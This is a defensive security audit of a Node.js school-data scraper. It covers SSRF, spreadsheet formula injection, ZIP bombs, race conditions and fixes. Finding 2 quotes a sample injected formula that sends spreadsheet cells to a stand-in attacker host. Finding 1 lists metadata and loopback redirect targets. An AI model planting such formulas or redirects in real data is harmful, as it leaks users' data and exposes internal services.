# School Info Scraper — Bug Audit & Fix Plan

**Audit date:** 2026-12-15
**Scope:** Read-only review of the `school-info-scraper` project: Node.js source (`src/`, `src/lib/`, `src/agent/`, `src/public/`), tests, the Google Apps Script (`google-sheet/Code.gs`), Docker/deploy files, config/secrets handling, and the installed dependency tree.
**Baseline:** `npm test` → **15 test files, 203 checks passing**. `npm audit` → **12 advisories: 2 high, 10 moderate**.
**Note:** Line numbers refer to the files as audited on 2026-12-15 and may shift after edits. No source files were modified during the audit. The six uncommitted files (`deploy/build-static.js`, `docs/ACCURACY.md`, `src/lib/windows-task.js`, `src/public/app.js`, `src/public/index.html`, `tests/scheduler-slack.test.js`) were treated as work in progress and left untouched. No secrets are reproduced below; `config.json` contains no credentials, and `.env` is git-ignored. The string `INTERNAL-ADMIN-SECRET-9f3a` in finding 1 is a marker invented for a local test, not a real secret.

---

## Summary

| Severity | Count | Areas |
|---|---:|---|
| High | 2 | Headless-browser SSRF; formula injection in the Google Sheet export |
| Medium | 5 | Results ZIP decompression bomb/future timestamps; workbook upload/import races and partial state; public-suffix over-grouping; unbounded memory/CPU; DNS-rebinding TOCTOU |
| Low | 5 | Malformed cookie → 500; shared temp file / run-lock races; oversized result uploads read to completion; scheduler edge/test gaps; dependency advisories with low practical reach |

---

## High severity

### 1. The headless-browser fallback validates only the first URL, so a public page can redirect the server into internal services

**Where:** `src/lib/browser-fetch.js:53-74` (the only `assertPublic(url)` call is on the initial URL, before launching Edge/Chrome); wired in at `src/lib/fetcher.js:145`. Contrast the plain HTTP path, which revalidates every redirect hop (`src/lib/fetcher.js:187-201`). `config.json` enables `crawl.headlessFallback` by default, and the Dockerfile supports installing Chromium (`INSTALL_CHROMIUM=1`).

**Why it matters:** A school page — or any page it links to — can return `302 Location: http://169.254.169.254/latest/meta-data/...`, `http://127.0.0.1:4477/api/...`, or an internal admin host. The headless browser follows the redirect and `--dump-dom` returns the response body. That DOM is then parsed as page text, so internal data can land in saved results and exported sheets. Subresources (`img`, `iframe`, scripts) are blind SSRF even when the dumped DOM does not contain the response. In server mode the Dockerfile sets `HOST=0.0.0.0`; cloud metadata, the dashboard itself, and other services on the container/host are reachable. Authentication does not help because the request originates from the server process.

**Evidence:** Reproduced locally with two loopback servers: server A (the only URL allowed by the `assertPublic` stub) returned `302` to server B, an "internal" server returning the marker `INTERNAL-ADMIN-SECRET-9f3a`. `fetchRenderedHtml` returned a DOM containing the marker. The initial URL was the only one checked.

**Fix:** Do not hand an unchecked URL to the browser. Practical options, in order of robustness:
1. Use CDP (`Fetch`/`Network` request interception) or a filtering proxy so *every* request the browser makes is validated, including subresources.
2. At minimum, pre-resolve the redirect chain with the existing manual-redirect loop and pass only the validated final URL — but note this still does not cover subresources or meta-refresh.
3. Add `--host-resolver-rules` entries mapping `169.254.169.254`, `localhost`, and metadata names to `~NOTFOUND`, and block private ranges at the container network policy.
4. Default `headlessFallback` to off in server mode unless the deployment explicitly needs it.

Add a regression test with a public→private redirect and a subresource request.

---

### 2. Scraped text is written to the user's Google Sheet as a live formula

**Where:** `google-sheet/Code.gs:517-520` — `writeValue_` calls `cell.setValue(text)` for plain fields; `cell.setNumberFormat('@')` at `:518` does not change Google's documented `setValue` behavior ("If it begins with `'='` it is interpreted as a formula"). It is called for every found field at `:457`. Values arrive from `src/lib/sheet-export.js:118-119` (website answers) and `:128-129` (Ravenna answers) without neutralization.

**Why it matters:** A school website can place `=IMPORTXML("https://attacker.example/?d="&A1,"//x")` or `=WEBSERVICE(...)` at the start of an extracted answer. When a teammate runs the Google Sheet export, the formula executes in their spreadsheet and can exfiltrate other cells (the rest of the school list, notes, other answers) or create a phishing `=HYPERLINK(...)`. The CSV export is already safe (`csvSafe`, `src/lib/spreadsheet-export.js:36-41`), and the XLSX export stores scraped strings as shared strings, not formulas (verified with ExcelJS 4.4.0), so this is specific to the Apps Script path.

**Evidence:** Code path above, plus Google's `Range.setValue` documentation. The existing test at `tests/apps-script.test.js:391-408` passes for the wrong reason: the fake's `autoParse` returns the raw string when the number format is `'@'` (`tests/apps-script.test.js:52-58`), so it does not model Google's parsing. A real cell would treat the leading `=` as a formula. This was not executed against a live Google Sheet; the conclusion rests on the documented API behavior and the code path.

**Fix:** Route all scraped text through a `sheetSafe()` that prefixes a leading apostrophe for `^[=+@-]`, or write it through `setRichTextValue` (the link path already uses rich text at `:522-528`, which is text-only). Fix the fake `setValue` to parse `=` regardless of number format, and add tests for `=`, `+`, `-`, and `@` values. Sanitize in `sheet-export.js` as defense in depth, mirroring `csvSafe`.

---

## Medium severity

### 3. Results-package import trusts the ZIP's declared size (decompression bomb) and accepts future timestamps

**Where:** `src/lib/results-package.js:13-15` (limits: 4 MB/file, 1500 files, 200 MB total), `:72-77` (uses `entry._data.uncompressedSize`, then `entry.async('string')`), `:84` (`r.scrapedAt > local.scrapedAt`); `src/server.js:307-321` (100 MB request body, `importPackage` runs in the server process).

**Why it matters:** `uncompressedSize` comes from the ZIP central directory and is attacker-controlled. JSZip still inflates the full entry before reporting a size mismatch, so a 1-byte declaration can expand to hundreds of MB/GBs, and a 100 MB compressed upload can exhaust the server's heap. Unlike workbook import, this runs in-process, so the dashboard dies with it. Separately, `validResult` only checks that `Date.parse` is finite (`:40`); a crafted `scrapedAt` in year 9999 permanently shadows every local result because only a "newer" result replaces it (`:84`).

**Evidence:** A crafted ZIP with the central/local uncompressed size patched to 1 byte, actual content 24 MB, inflated fully (heap delta ≈23.9 MB) before JSZip threw "Bug : uncompressed data size mismatch"; `importPackage` classified it `invalid`. The guard did not prevent the allocation.

**Fix:** Stream each entry (`nodeStream()`) and abort at `MAX_FILE` actual bytes; keep the declared size only as a cheap prefilter. Run the import in a child process with `--max-old-space-size` and a timeout, or add a hard global cap. Reject/clamp `scrapedAt` outside a sane window (for example, more than one day in the future) or compare against the local file's mtime, while preserving the "never delete, only replace newer" behavior.

---

### 4. Workbook upload/import is racy and not transactional

**Where:** `src/server.js:205-239` — fixed paths `data/workbook.xlsx.part` and `.previous`, no upload mutex; the error path at `:233-238` restores only `workbook.xlsx`. `/api/import` (`:499-504`) can run concurrently with another import, and `/api/schools/add|remove` (`:356-369`) can write `schools.json` while an import child is writing it. `src/import-workbook.js` writes `template.json` at `:134`, migrated results at `:247`, deletes `sheetDir` at `:253`, writes sheet files at `:259`, then writes `schools.json` at `:269`.

**Why it matters:** Two teammates uploading at once both write the same `.part`/`.previous`; streams interleave, one restore can restore the other's file, and the final workbook can be a hybrid. Even a single import that fails or times out after line 134 leaves `template.json`/`schools.json`/`sheetDir` in a mixed state, while the dashboard only puts back the `.xlsx`; the next page load shows a school list that does not match the sheet. The `execFile` timeout at `src/server.js:229` can kill the child mid-write, so this is reachable without disk corruption.

**Evidence:** Code-level: fixed temp paths, no lock covering import, sequential non-staged writes, and a restore path that covers only the workbook file. (Not reproduced live because the live `data/` directory was intentionally left untouched.)

**Fix:** Use a unique temp name per upload (`workbook.<uuid>.part`), an in-process import mutex shared by `/api/workbook` and `/api/import`, and an on-disk lock for multi-process deployments. Build all outputs in a staging directory and swap `schools.json`, `sheetDir`, and `template.json` atomically at the end; keep a backup of the previous data set and restore it on any failure. Add tests that run two imports concurrently and kill one mid-write.

---

### 5. `baseDomain` collapses public suffixes, so the crawler and saved-page checks treat unrelated schools as one site

**Where:** `src/lib/util.js:91-97`; call sites `src/lib/crawl.js:138-141` (site scope), `:302` (manual crawl), `:319` (portal detection), and `src/lib/manual-pages.js:66` (saved-page URL validation).

**Why it matters:** The heuristic only recognizes `co|ac|org|gov|sch|edu|com|net` + a two-letter country code. Reproduced:

| Host | `baseDomain` | Consequence |
|---|---|---|
| `school.k12.ca.us` | `ca.us` | every `*.ca.us` site is "same site" |
| `another.k12.ca.us` | `ca.us` | another California school is accepted |
| `stmarys.bham.sch.uk` | `bham.sch.uk` | every Birmingham `*.sch.uk` school shares scope |
| `stjohns.bham.sch.uk` | `bham.sch.uk` | same |
| `arden.nsw.edu.au` | `nsw.edu.au` | the school label is dropped; every NSW school shares scope |

The Public Suffix List lists `k12.ca.us`, `*.sch.uk`, and `nsw.edu.au` as suffixes, so the registrable domain is the full `school.k12.ca.us`, `bham.sch.uk`, or `arden.nsw.edu.au`. Impact: the crawler may follow links to other schools/districts and attribute their text to this school; a saved page from another school under the same suffix passes `sameSiteAddress`; `apply.`/`portal.` subdomains under the same suffix are no longer recognized as portals. There are no `baseDomain` tests.

**Fix:** Use a PSL implementation (`psl` or `tldts`) and compare eTLD+1, optionally with a small private-suffix allowlist; or add explicit handling for `k12.*.us`, `*.sch.uk`, and `*.edu.au`. Add regression tests for the hosts above plus `school.co.uk` and `sub.school.co.uk`.

---

### 6. Server-process memory/CPU is unbounded in three paths

**Where:**
- **Saved pages:** `src/lib/manual-pages.js:20-21` (15 MB/file, 60 files), `:96,98`, `:180-188` (all `_html` strings are held until after the loop); `build` runs in-process at `src/server.js:395`.
- **Workbook XML:** `src/lib/xlsx-lean.js:75-101` inflates `workbook.xml`, rels, and every sheet XML with no size cap; the upload limit is 150 MB *compressed* at `src/server.js:209`.
- **PDFs:** `src/lib/fetcher.js:300-314` and `src/lib/crawl.js:272-275` parse up to 4 PDFs per site concurrently, across up to 12 sites, with `Promise.race` that cannot cancel `pdf-parse`; the 45 s timer cannot fire while the event loop is blocked by CPU work.

**Why it matters:** 60 × 15 MB ≈ 900 MB of raw HTML in one request (plus parse structures), enough to OOM a 512 MB/1 GB container; the build endpoint has no guard against two clicks. An XLSX can inflate from 150 MB to GBs; the child can die and leave partial state (finding 4). Up to 48 concurrent PDF parses of 20 MB files can stall the dashboard and exhaust memory. This is authenticated/self-inflicted (a crafted workbook or ZIP, or a school site with large PDFs), but a normal 60-page saved archive is enough for the first case.

**Evidence:** Arithmetic and code paths; `_html` deletion is after the loop at `manual-pages.js:188`; PDF `Promise.all` at `crawl.js:272-275`; xlsx inflation at `xlsx-lean.js:77,93,96-100`.

**Fix:** Delete `_html` immediately after `recordFromBytes` (it is not used by `crawlFromPages`), cap total bytes for one build (for example, 150 MB) with a clear error, and add a build mutex. In `xlsx-lean`, cap the sum of declared uncompressed sizes as a prefilter, stream-inflate with an actual byte cap, and run the import child with `--max-old-space-size=512` and a shorter timeout. Parse PDFs in a worker/child with a hard kill, or cap global PDF parsing to 1–2 at a time; do not rely on `Promise.race` for CPU work.

---

### 7. SSRF validation is TOCTOU; DNS can rebind between `assertPublicUrl` and `fetch`

**Where:** `src/lib/fetcher.js:79-97` resolves the host with `dnsLookup` and checks private IPs; `:142` uses plain `fetch`; `:187-190` validates each URL and then calls `fetch`, which resolves the host again.

**Why it matters:** A malicious authoritative DNS server can answer the validation lookup with a public IP and the connection lookup with `127.0.0.1`/`169.254.169.254`. Redirect checks do not help because each hop is validated before a separate resolution. This is the same class as the `ce-compass` finding; it is harder to exploit than finding 1 but real for a server reading untrusted school domains.

**Fix:** Pin the validated address for the connection: use an undici `Agent` with a custom `lookup` that returns the already-checked IP (preserving SNI/Host), or connect to the IP with the original `Host` header for HTTP and a custom `servername` for HTTPS. Add a test with a DNS stub that returns different answers on the second lookup and assert the request is blocked. The headless browser needs network-level blocking (finding 1), not just this.

---

## Low severity / hardening

### 8. A malformed cookie turns every request into HTTP 500

**Where:** `src/auth.js:88-95` — `decodeURIComponent` is unguarded; `:108-111` — `authenticate` calls `cookies(req)` for every request when sign-in is enabled. The top-level catch is `src/server.js:703-706`.

**Why it matters:** `Cookie: session=%` throws `URIError: URI malformed`. `authenticate` runs before routing, so `/api/overview` and `/` return 500 until the cookie is cleared. `/auth/logout` and `/auth/login?switch=1` still work, so it is recoverable, but any client or proxy that sends a malformed cookie can make the dashboard look down.

**Evidence:** Reproduced against a live server: `GET /api/overview` with `Cookie: session=%` → 500; the same request without the cookie → 401 (or a 302 to the sign-in page for `/`).

**Fix:** Wrap each `decodeURIComponent` in try/catch and ignore the malformed pair (treat it as absent); add a test that sends `session=%` and expects 401/302, not 500. Guard any other request-derived `decodeURIComponent` the same way.

---

### 9. `writeJson` uses a shared temp name, and the scrape lock is check-then-write

**Where:** `src/lib/util.js:57-63` (`file + '.tmp'`); `src/scrape.js:105-115` (`otherRun()` then `writeLock()`); `src/server.js:744` (server startup deletes `run.lock`).

**Why it matters:** The server, the import child, and a second scrape process can write the same `schools.json`/`run.lock` temp path; one rename can move the other's partially written file, and a failed rename can leave the temp behind. `otherRun()`/`writeLock()` is not atomic, so two processes started in the same tick can both pass; startup `rmSync` can also delete a live orphan's lock. The window is small, but the consequence is a corrupted list or a double crawl.

**Fix:** Use a unique temp name (`file + '.' + process.pid + '.' + crypto.randomUUID() + '.tmp'`), clean it up on error, and keep the atomic `rename`. Acquire the run lock with `fs.openSync(LOCK, 'wx')` and a heartbeat; remove only your own lock; do not delete a lock at startup unless the PID is dead. Consider a single-writer queue for `schools.json` or a file lock.

---

### 10. Oversized results uploads are read to completion

**Where:** `src/server.js:311-316`.

**Why it matters:** Once `size > MAX`, the code stops pushing chunks but keeps reading until `end`; a slow or malicious client can hold a connection and send arbitrary data, and the response is delayed until the body ends. The workbook path uses `pipeline` and destroys the request, so the results path is inconsistent.

**Fix:** Set `tooBig`, `req.destroy()` (or `req.resume()` with a hard cap and an immediate 413), and stop reading; add a test with a body larger than the cap.

---

### 11. Scheduler biweekly/DST edge cases are untested

**Where:** `src/lib/scheduler.js:52-57` (biweekly `afterRun`), `:167-172` (`markStarted`); tests `tests/scheduler-slack.test.js:96-100`.

**Why it matters:** If `afterRun` is true on the target day but before the target time, the biweekly branch returns +7 days, not +14. Reproduced: base Tue 2026-12-15 09:00, target Tue 14:00 → next Tue 14:00 (7 days). Current callers only call `markStarted` when `isDue` (at/after target), so it is not reachable through the normal UI, but the function is exported and the test gap hides a future regression. On DST spring-forward, `setHours(2,30)` becomes 3:30, so a 2:30 schedule runs an hour late.

**Fix:** Normalize `afterRun` to first advance to the next occurrence (`while (d <= fromMs) d += 7`) and then add 14 days for biweekly; add tests for before/at/after target and the DST transition; document the DST behavior.

---

### 12. Dependency advisories: 12, but current code paths do not reach the vulnerable features

**Where:** `package.json:20-22`; `npm audit` reports 2 high and 10 moderate. `src/lib/xlsx-lean.js:100` (`wb.xlsx.load`) and `src/lib/spreadsheet-export.js:276` (`wb.xlsx.writeBuffer`) use ExcelJS's JSZip paths; `node_modules/exceljs/lib/stream/xlsx/workbook-reader.js:5` is the only `unzipper` use, and the streaming reader is not used by the app.

**Why it matters:** The high advisory is `unzipper`'s Zip Slip in the streaming reader; the app does not use that reader and does not extract entries to disk. `archiver`, `zip-stream`, `glob`, and `rimraf` are only in ExcelJS's streaming writer (not used). `uuid`'s advisory requires v3/v5/v6 with a `buf` argument (not used). `cheerio`/`css-what` selectors are hard-coded, not user input. Practical exposure is therefore low today, but `npm audit fix` proposes breaking downgrades (`exceljs` 1.7.0, `cheerio` 0.22.0), so do not run it blindly. `exceljs` 4.4.0 is the latest release, and no upstream fix is available yet.

**Fix:** Track ExcelJS 4.4.x/5 for an `unzipper` bump (or add a narrowly scoped `overrides` for `unzipper` if the streaming APIs remain unused and the tests pass), and upgrade `cheerio`/`css-select` when a fixed combination is available. Add a CI `npm audit --omit=dev` gate with an allowlist for these known-unreachable advisories. Keep `jszip` at 3.10.2 (no advisory) for the results/ZIP paths.

---

## What looked sound

- **Tests:** `npm test` → 15 files, **203 checks passing**, including security, scheduler, saved-page, source-reader, and Apps Script tests.
- **Static serving:** the path is joined under `PUBLIC`, checked with `startsWith(PUBLIC + path.sep)`, and the MIME map is an allowlist (`src/server.js:701-703`); no traversal or arbitrary MIME.
- **Code viewer:** `/api/code` uses an exact `CODE_FILES.includes` allowlist (`src/lib/dashboard-data.js:89,238-239`), and the dashboard renders lines as DOM text nodes, not HTML.
- **CSV/XLSX exports:** CSV applies `csvSafe` to every header and cell (`src/lib/spreadsheet-export.js:36-41,181-186`) and sanitizes the file name (`:173-175`); XLSX writes scraped strings as shared strings (verified with ExcelJS 4.4.0), not formulas. CSV formula injection is therefore a non-finding; the Google Sheet path is the exception (finding 2).
- **Auth:** signed HMAC session with timing-safe comparison (`src/auth.js:72-86`), `safeNext` open-redirect guard (`:145`), `originAllowed` CSRF checks (`:133-140`), OAuth state/nonce/PKCE and issuer/aud/exp/`email_verified` checks (`:205-233`), host allowlist and fail-closed startup (`:27-53`, `src/server.js:739-744`). Malformed cookies are the exception (finding 8).
- **Plain HTTP fetcher:** scheme/host/DNS/IP validation, manual redirects revalidated per hop (`src/lib/fetcher.js:187-201`), redirect cap, robots handling, per-host delay, and content-length plus streamed body caps (`:207-217`).
- **Results package:** the entry-name regex prevents path traversal (`src/lib/results-package.js:68`); `validResult` checks `id`, status, and fields; unknown results are skipped; existing results are never deleted and are only replaced by a newer timestamp. The size guard is the exception (finding 3).
- **Agent:** tools are read-only over saved data (`search_schools`, `get_school_facts`, `coverage_overview`, `list_findings`, `search_scraped_pages`, `get_schedule_status`); proposals (`propose_scrape`, `propose_add_school`, `propose_sheet_file`, `propose_spreadsheet`) require the user; emitted errors and logs are passed through `redactSecrets`.
- **Secrets:** `config.json` contains no credentials; `.env` is git-ignored and Docker-ignored; the Google export token is written with mode `0o600` (`src/lib/sheet-export.js:45,54`). The audit intentionally does not print any environment values.
- **Uncommitted work:** the six modified files were not changed; the Accuracy-tab removal is consistent with the updated `docs/ACCURACY.md`.

---

## Fix plan checklist

**Status on 2026-12-15 (second pass):** items marked [x] were fixed in the working tree (uncommitted) with regression tests in `tests/audit-fixes.test.js`
and `tests/apps-script.test.js`; each test was checked by breaking the fix on purpose. Items marked [ ] were not touched.

### P0 — before the next hosted deploy

- [x] **Headless SSRF (1):** every request the headless browser makes (page, redirects, images, frames, scripts) now goes through a local filtering proxy that applies `assertPublicUrl`; `--proxy-bypass-list=<-loopback>` makes even 127.0.0.1 go through it. Tested with a real Edge/Chrome against a public page that redirects to, and embeds an image, frame and script from, a private server (never reached). *Left open:* the proxy looks the host up again to connect, so DNS rebinding (finding 7) is still possible on this path.
- [x] **Google Sheet formula injection (2):** `writeValue_` writes any answer starting with `=`, `+`, `-` or `@` as rich text (text only). The test's fake spreadsheet now turns a leading `=` into a formula whatever the number format (the old test passed for the wrong reason: with the stricter fake it failed before the fix). *Note:* the cell format `@` may already have kept such values as text in real Google Sheets; I could not test a live Sheet, so the fix does not depend on it. *To take effect, paste the updated `google-sheet/Code.gs` into the Apps Script project of the teammate's sheet.*
- [x] **Results ZIP (3):** each entry is read in pieces and abandoned once it passes the 4 MB cap (the size in the header is only a prefilter); a result dated more than a day in the future is refused. *Limit:* one packed piece (16 KB) can still inflate to about 17 MB before the check fires, so a bomb costs at most that, not gigabytes. Running the import in a child process was not done.
- [ ] **Workbook import (4):** unique temp names, an import mutex and a staged atomic swap. Not touched.

### P1 — reliability & security

- [ ] **Domains (5):** `baseDomain` still uses the old heuristic. Needs a public-suffix list (`psl`/`tldts`) or explicit rules, plus tests.
- [ ] **Manual pages (6):** `_html` release, total-byte cap and build mutex. Not touched.
- [ ] **XLSX/PDF (6):** inflate cap, child heap limit, killable PDF worker. Not touched.
- [ ] **DNS rebinding (7):** pin the validated IP for the connection. Not touched.
- [x] **Cookie decoding (8):** a malformed pair (`session=%`) is ignored instead of turning every request into a 500. Fixed in the School Info Sheet and in the two copies of `auth.js` (Competitor Scraper, Reporter Directory), with a check in each test file.
- [x] **`writeJson` temp name (9):** each write uses its own temp file and removes it on failure. *Not done:* the atomic run lock in `scrape.js` and the start-up deletion of `run.lock`.

### P2 — polish & follow-up

- [x] **Uploads (10):** an upload over 100 MB gets 413 as soon as the cap is passed and the rest is not read (tested against the real server).
- [x] **Scheduler (11):** biweekly `afterRun` now gives the first target time at least 13 days away (reproduced: 7.2 days before the fix, 14 days after). The audit's suggested formula would have given 21 days for a run after the target time, so a different one was used. *Not done:* the DST spring-forward test (a 2:30 schedule runs at 3:30 that day; this is how JavaScript dates behave).
- [ ] **Dependencies (12):** not touched (no safe upgrade exists yet).
- [x] **Regression tests:** added for every item marked [x] above; the full suite was run (see the message that came with this change).

---

## Verification commands after fixes

```powershell
cd "G:\Cardinal Education\school-info-scraper"
npm test
npm audit --omit=dev

# Use a copy of data/ for these; do not point them at the live data directory.
$env:DATA_DIR = "$env:TEMP\sis-audit-data"
node src/import-workbook.js "$env:TEMP\sis-audit-data\workbook.xlsx"

# Local dashboard
$env:PORT = 4477
node src/server.js --no-browser

# Malformed cookie should be 401/302, not 500
curl.exe -i -H "Cookie: session=%" http://127.0.0.1:4477/api/overview

# SSRF regression: a public test page that 302s to http://127.0.0.1:<closed-port>
# must not render the internal response; a subresource to a private host must be blocked.

# Formula regression: run the Apps Script test with a fake setValue that treats a
# leading "=" as a formula regardless of the '@' number format; the cell must stay text.
```
